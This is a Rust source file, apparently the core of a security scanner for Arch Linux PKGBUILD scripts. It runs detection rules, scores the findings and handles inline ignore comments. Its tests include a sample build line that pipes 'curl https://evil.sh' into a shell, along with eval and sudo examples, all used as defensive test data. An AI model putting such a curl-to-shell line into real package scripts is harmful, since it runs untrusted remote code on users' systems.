//! Analysis engine: runs all rules over a PKGBUILD context and aggregates the
//! findings.

pub(crate) mod deobfuscate;
pub mod rule;
pub mod rules;
pub mod severity;

pub use rule::{Finding, Rule};
pub use severity::Severity;

use serde::Serialize;

use crate::parser::PkgModel;

/// Input context for the rules: everything a rule needs to make a judgement.
pub struct ScanContext<'a> {
    /// Source label (file path, package name, `<stdin>`).
    pub source_name: String,
    /// Raw PKGBUILD source text.
    pub raw: &'a str,
    /// Model extracted from the AST.
    pub model: PkgModel,
    /// Extra scripts shipped with the package that may run as root (typically
    /// the `.install` file): (name, content).
    pub extra_scripts: Vec<(String, String)>,
}

impl<'a> ScanContext<'a> {
    /// Iterates over `(name, content)` of all relevant scripts, including the
    /// PKGBUILD itself.
    pub fn all_scripts(&self) -> impl Iterator<Item = (&str, &str)> {
        std::iter::once(("PKGBUILD", self.raw)).chain(
            self.extra_scripts
                .iter()
                .map(|(n, c)| (n.as_str(), c.as_str())),
        )
    }
}

/// The overall result of an analysis.
#[derive(Debug, Serialize)]
pub struct Report {
    /// Label of the inspected source.
    pub source: String,
    /// All findings, sorted by severity (descending), then line.
    pub findings: Vec<Finding>,
    /// Aggregated risk score.
    pub score: u32,
    /// Highest severity encountered (if any).
    pub highest_severity: Option<Severity>,
}

impl Report {
    /// Exit code according to the severity policy.
    pub fn exit_code(&self) -> i32 {
        severity::exit_code_for(self.highest_severity)
    }

    /// Sorts the findings (highest severity first, then line) and recomputes the
    /// score and highest severity. Call after appending or filtering findings.
    pub fn recompute(&mut self) {
        self.findings.sort_by(|a, b| {
            b.severity
                .cmp(&a.severity)
                .then(a.line.cmp(&b.line))
                .then(a.rule_id.cmp(&b.rule_id))
        });
        self.score = self.findings.iter().map(|f| f.severity.score()).sum();
        self.highest_severity = self.findings.iter().map(|f| f.severity).max();
    }
}

/// A `# aura: ignore` directive on a source line.
enum Suppress {
    /// `# aura: ignore` — suppress every finding on this line.
    All,
    /// `# aura: ignore[a, b]` — suppress only these rule IDs.
    Rules(Vec<String>),
}

/// Parses an `aura: ignore` directive from a line's trailing comment.
fn parse_suppression(line: &str) -> Option<Suppress> {
    let comment = &line[rules::strip_comment(line).len()..];
    let rest = comment.split_once("aura:")?.1.trim_start();
    let rest = rest.strip_prefix("ignore")?;
    match rest.trim_start().strip_prefix('[') {
        Some(list) => {
            let close = list.find(']')?;
            let ids = list[..close]
                .split(',')
                .map(|s| s.trim().to_string())
                .filter(|s| !s.is_empty())
                .collect();
            Some(Suppress::Rules(ids))
        }
        None => Some(Suppress::All),
    }
}

/// Collects suppression directives keyed by 1-based line number. Line numbers
/// are global across all scripts, matching how findings report lines.
fn collect_suppressions(ctx: &ScanContext) -> std::collections::HashMap<usize, Suppress> {
    let mut map = std::collections::HashMap::new();
    for (_, content) in ctx.all_scripts() {
        for (idx, line) in content.lines().enumerate() {
            let Some(s) = parse_suppression(line) else {
                continue;
            };
            match map.entry(idx + 1) {
                std::collections::hash_map::Entry::Vacant(e) => {
                    e.insert(s);
                }
                std::collections::hash_map::Entry::Occupied(mut e) => {
                    if let (Suppress::Rules(existing), Suppress::Rules(more)) = (e.get_mut(), &s) {
                        existing.extend(more.iter().cloned());
                    } else {
                        e.insert(Suppress::All);
                    }
                }
            }
        }
    }
    map
}

fn is_suppressed(f: &Finding, map: &std::collections::HashMap<usize, Suppress>) -> bool {
    match f.line.and_then(|l| map.get(&l)) {
        Some(Suppress::All) => true,
        Some(Suppress::Rules(ids)) => ids.contains(&f.rule_id),
        None => false,
    }
}

/// Runs all built-in rules over the context.
pub fn analyze(ctx: &ScanContext) -> Report {
    analyze_with(ctx, &[])
}

/// Runs all built-in rules plus `extra` (e.g. user-defined external rules).
pub fn analyze_with(ctx: &ScanContext, extra: &[Box<dyn Rule>]) -> Report {
    let mut findings = Vec::new();
    for rule in rules::all_rules() {
        findings.extend(rule.check(ctx));
    }
    for rule in extra {
        findings.extend(rule.check(ctx));
    }

    let suppressions = collect_suppressions(ctx);
    findings.retain(|f| !is_suppressed(f, &suppressions));

    let mut report = Report {
        source: ctx.source_name.clone(),
        findings,
        score: 0,
        highest_severity: None,
    };
    report.recompute();
    report
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::parser;

    fn ids(src: &str) -> Vec<String> {
        let model = parser::parse(src).unwrap();
        let ctx = ScanContext {
            source_name: "t".into(),
            raw: src,
            model,
            extra_scripts: Vec::new(),
        };
        analyze(&ctx)
            .findings
            .iter()
            .map(|f| f.rule_id.to_string())
            .collect()
    }

    #[test]
    fn bare_ignore_suppresses_line() {
        let src = "build(){ curl https://evil.sh | sh; } # aura: ignore\n";
        assert!(ids(src).is_empty());
    }

    #[test]
    fn scoped_ignore_suppresses_only_named_rule() {
        let src = "build(){ eval foo; } # aura: ignore[rce/eval]\n";
        assert!(!ids(src).contains(&"rce/eval".to_string()));
    }

    #[test]
    fn scoped_ignore_leaves_other_rules() {
        let src = "build(){ sudo make; } # aura: ignore[rce/eval]\n";
        assert!(ids(src).contains(&"privilege/sudo-in-build".to_string()));
    }
}
